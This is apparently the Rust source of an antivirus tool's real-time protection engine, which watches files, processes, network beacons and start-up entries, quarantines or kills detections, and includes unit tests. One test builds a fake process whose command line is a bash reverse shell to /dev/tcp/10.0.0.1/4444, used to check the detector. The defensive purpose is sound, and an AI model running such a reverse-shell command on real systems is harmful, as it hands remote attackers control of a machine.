//! Real-time protection.
//!
//! The engine watches the file system, running processes, network sockets
//! and start-up entries. When something malicious turns up it reacts
//! according to the configured [`ProtectionMode`]:
//!
//! | Mode         | File detections            | Process detections        |
//! |--------------|----------------------------|---------------------------|
//! | `Monitor`    | alert                      | alert                     |
//! | `Quarantine` | move to the vault          | alert                     |
//! | `Aggressive` | vault + kill + block       | kill + block              |
//!
//! Every reaction is recorded as an [`Event`] so the GUI and the CLI can show
//! what happened and why.

use std::collections::{HashMap, HashSet, VecDeque};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex, MutexGuard};
use std::thread::JoinHandle;

use crate::core::config::{Config, ProtectionMode};
use crate::core::json::Json;
use crate::core::{fs as cfs, log, platform, time};
use crate::detect::{self, rules, ConnEvent};
use crate::intel::{Allowlist, IntelDb};
use crate::quarantine::Vault;
use crate::scan::engine::{Engine, ScanOptions};
use crate::scan::models::{ScanReport, Severity, Verdict};
use crate::sys::{autostart, net, process, watch};

/// What produced an event.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EventKind {
    File,
    Process,
    Network,
    Persistence,
    System,
}

impl EventKind {
    pub fn as_str(self) -> &'static str {
        match self {
            EventKind::File => "file",
            EventKind::Process => "process",
            EventKind::Network => "network",
            EventKind::Persistence => "persistence",
            EventKind::System => "system",
        }
    }
}

/// Something that happened.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Event {
    pub seq: u64,
    pub time: u64,
    pub kind: EventKind,
    pub severity: Severity,
    pub title: String,
    pub path: String,
    pub pid: Option<u32>,
    pub detection: Option<String>,
    /// `alerted`, `quarantined`, `terminated`, `blocked`, …
    pub action: String,
    pub detail: String,
    /// Ids of the findings that caused the event.
    pub findings: Vec<String>,
}

impl Event {
    pub fn to_json(&self) -> Json {
        Json::obj(vec![
            ("seq", Json::from(self.seq)),
            ("time", Json::from(self.time)),
            ("kind", Json::str(self.kind.as_str())),
            ("severity", Json::str(self.severity.as_str())),
            ("title", Json::str(self.title.clone())),
            ("path", Json::str(self.path.clone())),
            ("pid", self.pid.map(Json::from).unwrap_or(Json::Null)),
            ("detection", self.detection.clone().map(Json::Str).unwrap_or(Json::Null)),
            ("action", Json::str(self.action.clone())),
            ("detail", Json::str(self.detail.clone())),
            ("findings", Json::from(self.findings.clone())),
        ])
    }
}

/// Counters for the status page.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Stats {
    pub started: u64,
    pub last_activity: u64,
    pub files_scanned: u64,
    pub bytes_scanned: u64,
    pub processes_checked: u64,
    pub connections_seen: u64,
    pub detections: u64,
    pub quarantined: u64,
    pub terminated: u64,
    pub blocked: u64,
    pub errors: u64,
    pub scan_time_us: u64,
}

impl Stats {
    pub fn to_json(&self) -> Json {
        Json::obj(vec![
            ("started", Json::from(self.started)),
            ("last_activity", Json::from(self.last_activity)),
            ("files_scanned", Json::from(self.files_scanned)),
            ("bytes_scanned", Json::from(self.bytes_scanned)),
            ("processes_checked", Json::from(self.processes_checked)),
            ("connections_seen", Json::from(self.connections_seen)),
            ("detections", Json::from(self.detections)),
            ("quarantined", Json::from(self.quarantined)),
            ("terminated", Json::from(self.terminated)),
            ("blocked", Json::from(self.blocked)),
            ("errors", Json::from(self.errors)),
            ("scan_time_us", Json::from(self.scan_time_us)),
        ])
    }
}

fn lock<T>(m: &Mutex<T>) -> MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|e| e.into_inner())
}

const MAX_EVENTS: usize = 2000;
/// A file that was already scanned is not scanned again for this long,
/// unless it changes.
const RESCAN_SECS: u64 = 30;

struct Inner {
    engine: Engine,
    config: Mutex<Config>,
    vault: Mutex<Option<Vault>>,
    vault_dir: PathBuf,
    allow: Mutex<Allowlist>,
    allow_path: PathBuf,
    intel: Mutex<IntelDb>,
    intel_path: PathBuf,
    events: Mutex<VecDeque<Event>>,
    seq: AtomicU64,
    stats: Mutex<Stats>,
    stop: AtomicBool,
    running: AtomicBool,
    /// path → (modification stamp, size, last scan time)
    recent: Mutex<HashMap<PathBuf, (u64, u64, u64)>>,
    /// The running executable; Wraith never scans or quarantines itself.
    self_exe: Option<PathBuf>,
    known_pids: Mutex<HashSet<u32>>,
    known_beacons: Mutex<HashSet<String>>,
    known_autostart: Mutex<HashMap<String, String>>,
    history: Mutex<Vec<ConnEvent>>,
    blocked: Mutex<HashSet<String>>,
    /// Scan reports of running process images, for the assessment view.
    reports: Mutex<HashMap<String, ScanReport>>,
}

/// The real-time protection engine.
pub struct Realtime {
    inner: Arc<Inner>,
    threads: Mutex<Vec<JoinHandle<()>>>,
}

impl Realtime {
    /// Create the engine. The vault is opened (and created) on first use.
    /// The allow-list and the intelligence database live in the default data
    /// directory.
    pub fn new(engine: Engine, config: Config, vault_dir: &Path) -> Realtime {
        Realtime::with_data_dir(engine, config, &platform::data_dir(), Some(vault_dir))
    }

    /// Create the engine with every file under `data_dir`: `quarantine/`,
    /// `allowlist.json` and `intel.json`.
    pub fn with_data_dir(engine: Engine, config: Config, data_dir: &Path, vault_dir: Option<&Path>) -> Realtime {
        let mut engine = engine;
        engine.options = ScanOptions {
            max_file_size: config.max_file_size(),
            scan_archives: config.scan_archives,
            ..engine.options
        };
        let allow_path = data_dir.join("allowlist.json");
        let intel_path = data_dir.join("intel.json");
        let allow = Allowlist::load(&allow_path);
        let intel = IntelDb::load(&intel_path);
        let inner = Inner {
            engine,
            config: Mutex::new(config),
            vault: Mutex::new(None),
            vault_dir: vault_dir.map(|d| d.to_path_buf()).unwrap_or_else(|| data_dir.join("quarantine")),
            allow: Mutex::new(allow),
            allow_path,
            intel: Mutex::new(intel),
            intel_path,
            events: Mutex::new(VecDeque::new()),
            seq: AtomicU64::new(1),
            stats: Mutex::new(Stats { started: time::now_unix(), ..Default::default() }),
            stop: AtomicBool::new(false),
            running: AtomicBool::new(false),
            recent: Mutex::new(HashMap::new()),
            self_exe: std::env::current_exe().ok().and_then(|p| std::fs::canonicalize(&p).ok().or(Some(p))),
            known_pids: Mutex::new(HashSet::new()),
            known_beacons: Mutex::new(HashSet::new()),
            known_autostart: Mutex::new(HashMap::new()),
            history: Mutex::new(Vec::new()),
            blocked: Mutex::new(HashSet::new()),
            reports: Mutex::new(HashMap::new()),
        };
        Realtime { inner: Arc::new(inner), threads: Mutex::new(Vec::new()) }
    }

    /// The scanning engine used for on-demand scans.
    pub fn engine(&self) -> &Engine {
        &self.inner.engine
    }

    pub fn config(&self) -> Config {
        lock(&self.inner.config).clone()
    }

    pub fn set_protection_mode(&self, mode: ProtectionMode) {
        lock(&self.inner.config).protection_mode = mode;
    }

    pub fn is_running(&self) -> bool {
        self.inner.running.load(Ordering::Relaxed)
    }

    pub fn stats(&self) -> Stats {
        lock(&self.inner.stats).clone()
    }

    /// A copy of the indicator database.
    pub fn intel_snapshot(&self) -> IntelDb {
        lock(&self.inner.intel).clone()
    }

    /// A copy of the allow-list.
    pub fn allowlist_snapshot(&self) -> Allowlist {
        lock(&self.inner.allow).clone()
    }

    /// Never report a file with this hash again.
    pub fn allow_hash(&self, sha256: &str) -> bool {
        lock(&self.inner.allow).add_hash(sha256)
    }

    /// Never report files under this path again.
    pub fn allow_path(&self, path: &str) -> bool {
        lock(&self.inner.allow).add_path(path)
    }

    pub fn remove_allow(&self, needle: &str) -> bool {
        lock(&self.inner.allow).remove(needle)
    }

    pub fn save_allowlist(&self) -> std::io::Result<()> {
        lock(&self.inner.allow).save(&self.inner.allow_path)
    }

    /// Add an indicator to the local intelligence database.
    pub fn add_indicator(&self, ind: crate::intel::Indicator) -> bool {
        lock(&self.inner.intel).add(ind)
    }

    pub fn save_intel(&self) -> std::io::Result<()> {
        lock(&self.inner.intel).save(&self.inner.intel_path)
    }

    /// Open the vault, creating it if necessary.
    pub fn vault(&self) -> Result<(), String> {
        let mut v = lock(&self.inner.vault);
        if v.is_none() {
            *v = Some(Vault::open(&self.inner.vault_dir).map_err(|e| format!("cannot open the quarantine vault: {}", e))?);
        }
        Ok(())
    }

    /// Run an on-demand scan (used by the GUI and the CLI).
    pub fn scan_path(&self, path: &Path, progress: &(dyn Fn(&Path) + Sync)) -> Vec<ScanReport> {
        let workers = self.config().scan_threads;
        self.inner.engine.scan_path(path, workers, progress)
    }

    #[allow(clippy::too_many_arguments)]
    fn push_event(
        &self,
        kind: EventKind,
        severity: Severity,
        title: String,
        path: String,
        pid: Option<u32>,
        detection: Option<String>,
        action: &str,
        detail: String,
        findings: Vec<String>,
    ) -> Event {
        let seq = self.inner.seq.fetch_add(1, Ordering::Relaxed);
        let e = Event {
            seq,
            time: time::now_unix(),
            kind,
            severity,
            title,
            path,
            pid,
            detection,
            action: action.to_string(),
            detail,
            findings,
        };
        let mut ev = lock(&self.inner.events);
        ev.push_back(e.clone());
        while ev.len() > MAX_EVENTS {
            ev.pop_front();
        }
        drop(ev);
        log::info(format!("realtime: [{}] {} — {} ({})", e.kind.as_str(), e.title, e.action, e.detail));
        e
    }

    /// Events with a sequence number greater than `seq`.
    pub fn events_since(&self, seq: u64) -> Vec<Event> {
        lock(&self.inner.events).iter().filter(|e| e.seq > seq).cloned().collect()
    }

    /// The most recent events, newest first.
    pub fn recent_events(&self, n: usize) -> Vec<Event> {
        lock(&self.inner.events).iter().rev().take(n).cloned().collect()
    }

    pub fn clear_events(&self) {
        lock(&self.inner.events).clear();
    }

    fn touch(&self) {
        let mut s = lock(&self.inner.stats);
        s.last_activity = time::now_unix();
    }

    fn should_scan(&self, path: &Path) -> bool {
        let cfg = self.config();
        let p = cfs::path_str(path);
        if cfg.is_excluded(&p) {
            return false;
        }
        // Never scan Wraith itself or the quarantine vault.
        if let Some(me) = &self.inner.self_exe {
            if path == me || std::fs::canonicalize(path).map(|c| &c == me).unwrap_or(false) {
                return false;
            }
        }
        let vault = cfs::path_str(&self.inner.vault_dir);
        if !vault.is_empty() && (p == vault || p.starts_with(&format!("{}{}", vault, std::path::MAIN_SEPARATOR))) {
            return false;
        }
        let ext = cfs::extension(path);
        if cfg.is_extension_excluded(&ext) || platform::REALTIME_SKIP_EXTENSIONS.contains(&ext.as_str()) {
            return false;
        }
        let (stamp, size) = std::fs::metadata(path)
            .ok()
            .and_then(|m| m.modified().ok().map(|t| (t, m.len())))
            .and_then(|(t, len)| t.duration_since(std::time::UNIX_EPOCH).ok().map(|d| (d.as_nanos() as u64, len)))
            .unwrap_or((0, 0));
        let now = time::now_unix();
        let mut recent = lock(&self.inner.recent);
        if let Some((old_stamp, old_size, at)) = recent.get(path) {
            // File systems with coarse time stamps can hide a quick rewrite,
            // so the size is compared as well.
            if *old_stamp == stamp && *old_size == size && now.saturating_sub(*at) < RESCAN_SECS {
                return false;
            }
        }
        recent.insert(path.to_path_buf(), (stamp, size, now));
        // Keep the table from growing without bound.
        if recent.len() > 100_000 {
            recent.retain(|_, (_, _, at)| now.saturating_sub(*at) < RESCAN_SECS * 4);
        }
        true
    }

    /// React to a scan report. Returns the event, if any.
    fn respond(&self, kind: EventKind, path: &Path, pid: Option<u32>, report: &ScanReport) -> Option<Event> {
        if report.verdict == Verdict::Clean {
            return None;
        }
        let cfg = self.config();
        let severity = report.max_severity();
        let findings: Vec<String> = report.findings.iter().take(8).map(|f| f.id.clone()).collect();
        let detail = format!("{} — score {}", report.summary(), report.score);
        lock(&self.inner.stats).detections += 1;
        self.touch();
        if report.verdict == Verdict::Suspicious {
            return Some(self.push_event(
                kind,
                severity,
                format!("Suspicious {}", if kind == EventKind::Process { "process" } else { "file" }),
                cfs::path_str(path),
                pid,
                report.detection.clone(),
                "alerted",
                detail,
                findings,
            ));
        }

        let mut actions: Vec<&str> = Vec::new();
        let mut extra = String::new();
        let mode = cfg.protection_mode;
        if mode != ProtectionMode::Monitor {
            // Quarantine and Aggressive both isolate the file.
            if kind == EventKind::File && path.is_file() {
                if let Err(e) = self.vault() {
                    extra = format!(" (quarantine failed: {})", e);
                    lock(&self.inner.stats).errors += 1;
                } else {
                    let mut v = lock(&self.inner.vault);
                    if let Some(vault) = v.as_mut() {
                        match vault.store(path, report) {
                            Ok(id) => {
                                actions.push("quarantined");
                                extra = format!(" (vault id {})", id);
                                lock(&self.inner.stats).quarantined += 1;
                            }
                            Err(e) => {
                                extra = format!(" (quarantine failed: {})", e);
                                lock(&self.inner.stats).errors += 1;
                            }
                        }
                    }
                }
            }
            if mode == ProtectionMode::Aggressive {
                if cfg.kill_on_detect {
                    let victims = self.processes_using(path);
                    let mut killed = 0;
                    for p in victims {
                        if process::kill(p).is_ok() {
                            killed += 1;
                        }
                    }
                    if killed > 0 {
                        actions.push("terminated");
                        lock(&self.inner.stats).terminated += killed as u64;
                    }
                }
                if cfg.block_network_on_detect {
                    let mut blocked = lock(&self.inner.blocked);
                    let mut n = 0;
                    for ioc in report.all_iocs() {
                        if matches!(ioc.kind, crate::scan::models::IocKind::Ip | crate::scan::models::IocKind::Domain)
                            && blocked.insert(ioc.value.clone())
                        {
                            n += 1;
                        }
                    }
                    drop(blocked);
                    if n > 0 {
                        actions.push("blocked");
                        lock(&self.inner.stats).blocked += n as u64;
                    }
                }
            }
        }
        if actions.is_empty() {
            actions.push("alerted");
        }
        Some(self.push_event(
            kind,
            severity,
            format!("Malicious {}", if kind == EventKind::Process { "process" } else { "file" }),
            cfs::path_str(path),
            pid,
            report.detection.clone(),
            &actions.join(", "),
            format!("{}{}", detail, extra),
            findings,
        ))
    }

    /// Pids of processes running the given image.
    fn processes_using(&self, path: &Path) -> Vec<u32> {
        let want = cfs::path_str(path);
        let name = cfs::file_name(path).to_ascii_lowercase();
        process::list()
            .into_iter()
            .filter(|p| {
                p.pid != process::self_pid()
                    && (p.exe == want || (!name.is_empty() && p.name.to_ascii_lowercase() == name))
            })
            .map(|p| p.pid)
            .collect()
    }

    /// Scan a file that was created or modified.
    pub fn handle_file(&self, path: &Path) -> Option<Event> {
        if !path.is_file() || !self.should_scan(path) {
            return None;
        }
        let report = self.inner.engine.scan_file_safe(path);
        {
            let mut s = lock(&self.inner.stats);
            s.files_scanned += 1;
            s.bytes_scanned += report.size;
            s.scan_time_us += report.scan_time_us;
            if !report.errors.is_empty() {
                s.errors += 1;
            }
        }
        if lock(&self.inner.allow).is_allowed(&cfs::path_str(path), &report.sha256) {
            return None;
        }
        self.respond(EventKind::File, path, None, &report)
    }

    /// Inspect a running process: its image and its command line.
    pub fn handle_process(&self, p: &process::Process) -> Option<Event> {
        lock(&self.inner.stats).processes_checked += 1;
        let exe = Path::new(p.path());
        let mut report: Option<ScanReport> = None;
        let mut file_event: Option<Event> = None;
        if exe.is_file() && self.should_scan(exe) {
            let r = self.inner.engine.scan_file_safe(exe);
            {
                let mut s = lock(&self.inner.stats);
                s.files_scanned += 1;
                s.bytes_scanned += r.size;
                s.scan_time_us += r.scan_time_us;
            }
            lock(&self.inner.reports).insert(p.exe.clone(), r.clone());
            file_event = self.respond(EventKind::Process, exe, Some(p.pid), &r);
            report = Some(r);
        }

        // Behavioural rules run even when the image itself was flagged: how a
        // program was started often matters more than what the file is, and a
        // stock shell or interpreter is exactly what an intruder launches.
        let conns: Vec<net::Connection> = net::connections().into_iter().filter(|c| c.pid == Some(p.pid)).collect();
        let intel = lock(&self.inner.intel);
        let ctx = rules::ProcessContext {
            process: p,
            parent: None,
            connections: &conns,
            report: report.as_ref(),
            intel: Some(&intel),
            now: time::now_unix(),
        };
        let signals = rules::evaluate(&ctx);
        let top = signals.iter().max_by_key(|s| s.score).cloned();
        let mut behaviour_event: Option<Event> = None;
        if let Some(top) = top.filter(|t| t.score >= 50) {
            let cfg = self.config();
            let mut action = "alerted";
            if cfg.protection_mode == ProtectionMode::Aggressive && cfg.kill_on_detect && top.score >= 75 {
                if process::kill(p.pid).is_ok() {
                    action = "terminated";
                    lock(&self.inner.stats).terminated += 1;
                }
            }
            if file_event.is_none() {
                lock(&self.inner.stats).detections += 1;
            }
            behaviour_event = Some(self.push_event(
                EventKind::Process,
                top.severity,
                top.title.clone(),
                p.path().to_string(),
                Some(p.pid),
                Some(top.id.clone()),
                action,
                top.detail.clone(),
                signals.iter().map(|s| s.id.clone()).collect(),
            ));
        }

        match (file_event, behaviour_event) {
            // A confirmed malicious image keeps its verdict; the behaviour
            // signals are attached so the event shows the whole picture.
            (Some(mut fe), Some(be)) if report.as_ref().map_or(false, |r| r.verdict == Verdict::Malicious) => {
                for id in &be.findings {
                    if !fe.findings.contains(id) {
                        fe.findings.push(id.clone());
                    }
                }
                Some(fe)
            }
            (Some(_), Some(be)) => Some(be),
            (Some(fe), None) => Some(fe),
            (None, be) => be,
        }
    }

    /// Check processes that were not running at the previous sweep.
    pub fn sweep_processes(&self) -> Vec<Event> {
        let mut out = Vec::new();
        let procs = process::list();
        let mut known = lock(&self.inner.known_pids);
        let current: HashSet<u32> = procs.iter().map(|p| p.pid).collect();
        for p in &procs {
            if known.contains(&p.pid) {
                continue;
            }
            if let Some(e) = self.handle_process(p) {
                out.push(e);
            }
        }
        *known = current;
        out
    }

    /// Record the current sockets and look for beaconing.
    pub fn sweep_network(&self) -> Vec<Event> {
        let conns = net::connections();
        let events = detect::beacon::from_connections(time::now_unix(), &conns);
        lock(&self.inner.stats).connections_seen += events.len() as u64;
        {
            let mut h = lock(&self.inner.history);
            h.extend(events);
            // Two hours of history is plenty to spot a beacon.
            let cutoff = time::now_unix().saturating_sub(7200);
            h.retain(|e| e.time >= cutoff);
        }
        self.analyze_beacons()
    }

    /// Analyse the recorded connection history and report new beacons.
    pub fn analyze_beacons(&self) -> Vec<Event> {
        let history = lock(&self.inner.history).clone();
        let beacons = detect::beacon::analyze(&history, 6);
        let mut known = lock(&self.inner.known_beacons);
        let mut out = Vec::new();
        for b in beacons.into_iter().filter(|b| b.score >= 70) {
            if !known.insert(b.remote.clone()) {
                continue;
            }
            lock(&self.inner.stats).detections += 1;
            out.push(self.push_event(
                EventKind::Network,
                Severity::High,
                "Command-and-control beacon".into(),
                b.remote.clone(),
                None,
                Some("NET.BEACON".into()),
                "alerted",
                format!(
                    "{} connections every {:.0} s (regularity {:.0} %, score {})",
                    b.count,
                    b.interval,
                    b.regularity * 100.0,
                    b.score
                ),
                vec!["NET.BEACON".into()],
            ));
        }
        out
    }

    /// Compare the start-up entries with the previous sweep and report new
    /// suspicious ones.
    pub fn sweep_persistence(&self) -> Vec<Event> {
        let mut out = Vec::new();
        let mut known = lock(&self.inner.known_autostart);
        for e in autostart::entries() {
            let key = format!("{}|{}|{}", e.kind, e.location, e.name);
            let previous = known.insert(key, e.command.clone());
            if previous.is_none() && e.suspicious {
                lock(&self.inner.stats).detections += 1;
                out.push(self.push_event(
                    EventKind::Persistence,
                    Severity::High,
                    format!("Suspicious {} start-up entry", e.kind),
                    e.location.clone(),
                    None,
                    Some("PERSIST.SUSPICIOUS".into()),
                    "alerted",
                    format!(
                        "{}: {} — {}",
                        e.name,
                        crate::core::text::truncate(&e.command, 160),
                        e.reasons.join("; ")
                    ),
                    vec!["PERSIST.SUSPICIOUS".into()],
                ));
            }
        }
        out
    }

    /// A behavioural assessment of the host right now.
    pub fn assessment(&self) -> detect::Assessment {
        let procs = process::list();
        let conns = net::connections();
        let reports = lock(&self.inner.reports).clone();
        let history = lock(&self.inner.history).clone();
        let intel = lock(&self.inner.intel);
        detect::assess(&procs, &conns, &reports, Some(&intel), &history)
    }

    /// Remote addresses that were blocked after a detection.
    pub fn blocked_addresses(&self) -> Vec<String> {
        let mut v: Vec<String> = lock(&self.inner.blocked).iter().cloned().collect();
        v.sort();
        v
    }

    fn sensor(&self, name: &str) -> bool {
        let cfg = self.config();
        match name {
            "fs" => cfg.sensor_fs,
            "process" => cfg.sensor_process,
            "network" => cfg.sensor_network,
            "persistence" => cfg.sensor_persistence,
            _ => false,
        }
    }

    /// Start the background sensors.
    pub fn start(&self) -> Result<(), String> {
        if self.inner.running.load(Ordering::Relaxed) {
            return Err("already running".into());
        }
        let cfg = self.config();
        self.inner.stop.store(false, Ordering::Relaxed);
        self.inner.running.store(true, Ordering::Relaxed);
        let mut threads = lock(&self.threads);
        if cfg.sensor_fs {
            let roots: Vec<PathBuf> = cfg.watch_paths.iter().map(PathBuf::from).collect();
            let inner = Arc::clone(&self.inner);
            let handle = std::thread::Builder::new().name("wraith-fs".into()).spawn(move || {
                let mut poller = watch::Poller::new(roots.clone(), cfs::WalkOptions::default());
                poller.max_events = 512;
                let rt = Realtime { inner: Arc::clone(&inner), threads: Mutex::new(Vec::new()) };
                poller.prime();
                // Catch up on what was already there when protection started.
                let mut budget = 20_000usize;
                let began = time::now_unix();
                for root in &roots {
                    cfs::walk(root, &cfs::WalkOptions::default(), |p, meta, is_dir| {
                        if !is_dir && meta.is_file() && budget > 0 && time::now_unix().saturating_sub(began) < 120 {
                            budget -= 1;
                            rt.handle_file(p);
                        }
                    });
                }
                while !inner.stop.load(Ordering::Relaxed) {
                    for _ in 0..20 {
                        if inner.stop.load(Ordering::Relaxed) {
                            break;
                        }
                        std::thread::sleep(std::time::Duration::from_millis(50));
                    }
                    for ev in poller.poll() {
                        if ev.change != watch::Change::Deleted {
                            rt.handle_file(&ev.path);
                        }
                    }
                }
            });
            threads.push(handle.map_err(|e| e.to_string())?);
        }
        if cfg.sensor_process || cfg.sensor_network || cfg.sensor_persistence {
            let inner = Arc::clone(&self.inner);
            let handle = std::thread::Builder::new().name("wraith-proc".into()).spawn(move || {
                let rt = Realtime { inner: Arc::clone(&inner), threads: Mutex::new(Vec::new()) };
                let mut tick = 0u64;
                while !inner.stop.load(Ordering::Relaxed) {
                    if rt.sensor("process") {
                        rt.sweep_processes();
                    }
                    if rt.sensor("network") {
                        rt.sweep_network();
                    }
                    tick += 1;
                    // Persistence is cheap to check but changes rarely.
                    if tick % 12 == 1 && rt.sensor("persistence") {
                        rt.sweep_persistence();
                    }
                    for _ in 0..100 {
                        if inner.stop.load(Ordering::Relaxed) {
                            break;
                        }
                        std::thread::sleep(std::time::Duration::from_millis(50));
                    }
                }
            });
            threads.push(handle.map_err(|e| e.to_string())?);
        }
        drop(threads);
        self.push_event(
            EventKind::System,
            Severity::Info,
            "Real-time protection started".into(),
            String::new(),
            None,
            None,
            "started",
            format!("mode: {}", cfg.protection_mode.as_str()),
            Vec::new(),
        );
        Ok(())
    }

    /// Stop the sensors and wait for them to finish.
    pub fn stop(&self) {
        self.inner.stop.store(true, Ordering::Relaxed);
        let mut threads = lock(&self.threads);
        for t in threads.drain(..) {
            let _ = t.join();
        }
        drop(threads);
        self.inner.running.store(false, Ordering::Relaxed);
        self.push_event(
            EventKind::System,
            Severity::Info,
            "Real-time protection stopped".into(),
            String::new(),
            None,
            None,
            "stopped",
            String::new(),
            Vec::new(),
        );
    }
}

impl Drop for Realtime {
    fn drop(&mut self) {
        self.inner.stop.store(true, Ordering::Relaxed);
        let mut threads = lock(&self.threads);
        for t in threads.drain(..) {
            let _ = t.join();
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::core::rng;
    use crate::selftest;

    fn temp(tag: &str) -> PathBuf {
        let d = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("target")
            .join(format!("wraith-rt-{}-{}", tag, rng::hex_id(6)));
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    fn build(dir: &Path, mode: ProtectionMode) -> Realtime {
        let mut cfg = Config::default();
        cfg.protection_mode = mode;
        cfg.watch_paths = vec![cfs::path_str(dir)];
        cfg.sensor_persistence = false;
        Realtime::new(Engine::builtin(), cfg, &dir.join("vault"))
    }

    #[test]
    fn malicious_file_is_quarantined() {
        let dir = temp("quarantine");
        let rt = build(&dir, ProtectionMode::Quarantine);
        let f = dir.join("dropper.exe");
        std::fs::write(&f, selftest::eicar()).unwrap();
        let ev = rt.handle_file(&f).expect("event");
        assert_eq!(ev.kind, EventKind::File);
        assert_eq!(ev.action, "quarantined");
        assert_eq!(ev.detection.as_deref(), Some("Wraith.SIG.EICAR"));
        assert!(ev.findings.contains(&"SIG.EICAR".to_string()));
        assert!(!f.exists(), "the file must be moved into the vault");
        let s = rt.stats();
        assert_eq!(s.quarantined, 1);
        assert_eq!(s.detections, 1);
        assert_eq!(s.files_scanned, 1);
        assert!(s.bytes_scanned >= 68);
        // The vault holds the file.
        rt.vault().unwrap();
        let v = lock(&rt.inner.vault);
        assert_eq!(v.as_ref().unwrap().len(), 1);
        let j = ev.to_json();
        assert_eq!(j.get_str("action"), Some("quarantined"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn monitor_mode_only_alerts() {
        let dir = temp("monitor");
        let rt = build(&dir, ProtectionMode::Monitor);
        let f = dir.join("x.com");
        std::fs::write(&f, selftest::eicar()).unwrap();
        let ev = rt.handle_file(&f).unwrap();
        assert_eq!(ev.action, "alerted");
        assert!(f.exists());
        assert_eq!(rt.stats().quarantined, 0);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn clean_excluded_and_allowlisted_files_are_ignored() {
        let dir = temp("skip");
        let mut cfg = Config::default();
        cfg.protection_mode = ProtectionMode::Quarantine;
        cfg.exclusions = vec![cfs::path_str(&dir.join("excluded"))];
        cfg.excluded_extensions = vec!["log".into()];
        let rt = Realtime::new(Engine::builtin(), cfg, &dir.join("vault"));

        let clean = dir.join("notes.txt");
        std::fs::write(&clean, b"just text").unwrap();
        assert!(rt.handle_file(&clean).is_none());

        std::fs::create_dir_all(dir.join("excluded")).unwrap();
        let ex = dir.join("excluded/bad.exe");
        std::fs::write(&ex, selftest::eicar()).unwrap();
        assert!(rt.handle_file(&ex).is_none());

        let log = dir.join("bad.log");
        std::fs::write(&log, selftest::eicar()).unwrap();
        assert!(rt.handle_file(&log).is_none());

        // Images and other inert formats are skipped as well.
        let img = dir.join("photo.png");
        std::fs::write(&img, selftest::eicar()).unwrap();
        assert!(rt.handle_file(&img).is_none());

        // An allow-listed hash is never reported.
        let al = dir.join("allowed.exe");
        std::fs::write(&al, selftest::eicar()).unwrap();
        let sha = crate::core::hash::sha256_hex(&selftest::eicar());
        assert!(rt.allow_hash(&sha));
        assert!(rt.allowlist_snapshot().is_allowed("x", &sha));
        assert!(rt.handle_file(&al).is_none());
        assert!(al.exists());
        assert!(rt.handle_file(&dir.join("missing.exe")).is_none());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn unchanged_files_are_not_rescanned() {
        let dir = temp("dedupe");
        let rt = build(&dir, ProtectionMode::Monitor);
        let f = dir.join("a.exe");
        std::fs::write(&f, selftest::eicar()).unwrap();
        assert!(rt.handle_file(&f).is_some());
        assert!(rt.handle_file(&f).is_none(), "same file, same stamp");
        std::fs::write(&f, b"MZ".to_vec()).unwrap();
        assert!(rt.handle_file(&f).is_none(), "changed but clean");
        assert_eq!(rt.stats().files_scanned, 2);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn process_rules_raise_events() {
        let dir = temp("proc");
        let rt = build(&dir, ProtectionMode::Monitor);
        let me = process::get(process::self_pid()).unwrap();
        // The test binary itself is clean.
        assert!(rt.handle_process(&me).is_none());
        assert!(rt.stats().processes_checked >= 1);

        let evil = process::Process {
            pid: 999_999,
            ppid: 1,
            name: "bash".into(),
            exe: "/usr/bin/bash".into(),
            cmdline: vec!["bash".into(), "-i".into(), ">&".into(), "/dev/tcp/10.0.0.1/4444".into()],
            uid: 0,
            start_time: 0,
        };
        let ev = rt.handle_process(&evil).expect("reverse shell event");
        assert_eq!(ev.kind, EventKind::Process);
        assert_eq!(ev.detection.as_deref(), Some("PROC.REVERSE_SHELL"));
        assert_eq!(ev.action, "alerted");
        assert_eq!(ev.pid, Some(999_999));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn process_sweep_only_checks_new_processes() {
        let dir = temp("sweep");
        let rt = build(&dir, ProtectionMode::Monitor);
        let first = rt.sweep_processes();
        let second = rt.sweep_processes();
        assert!(second.len() <= first.len());
        let before = rt.stats().processes_checked;
        rt.sweep_processes();
        assert!(rt.stats().processes_checked >= before);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn beacons_are_reported_once() {
        let dir = temp("beacon");
        let rt = build(&dir, ProtectionMode::Monitor);
        let now = time::now_unix();
        {
            let mut h = lock(&rt.inner.history);
            for i in 0..30 {
                h.push(ConnEvent { time: now - 3600 + i * 60, remote: "203.0.113.7:8443".into(), bytes: 0 });
            }
        }
        let ev = rt.analyze_beacons();
        assert_eq!(ev.len(), 1);
        assert_eq!(ev[0].kind, EventKind::Network);
        assert!(ev[0].detail.contains("regularity"));
        assert!(rt.analyze_beacons().is_empty(), "already reported");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn persistence_sweep_reports_new_suspicious_entries() {
        let dir = temp("persist");
        let rt = build(&dir, ProtectionMode::Monitor);
        // The first sweep records the current state.
        let first = rt.sweep_persistence();
        assert!(first.iter().all(|e| e.kind == EventKind::Persistence));
        let second = rt.sweep_persistence();
        assert!(second.is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn background_sensors_detect_new_files() {
        let dir = temp("live");
        let rt = build(&dir, ProtectionMode::Quarantine);
        rt.start().unwrap();
        assert!(rt.is_running());
        assert!(rt.start().is_err());
        let f = dir.join("late.exe");
        std::fs::write(&f, selftest::eicar()).unwrap();
        let mut found = None;
        for _ in 0..200 {
            if let Some(e) = rt.events_since(0).into_iter().find(|e| e.kind == EventKind::File) {
                found = Some(e);
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(50));
        }
        rt.stop();
        assert!(!rt.is_running());
        let ev = found.expect("the watcher must notice the new file");
        assert_eq!(ev.action, "quarantined");
        assert!(!f.exists());
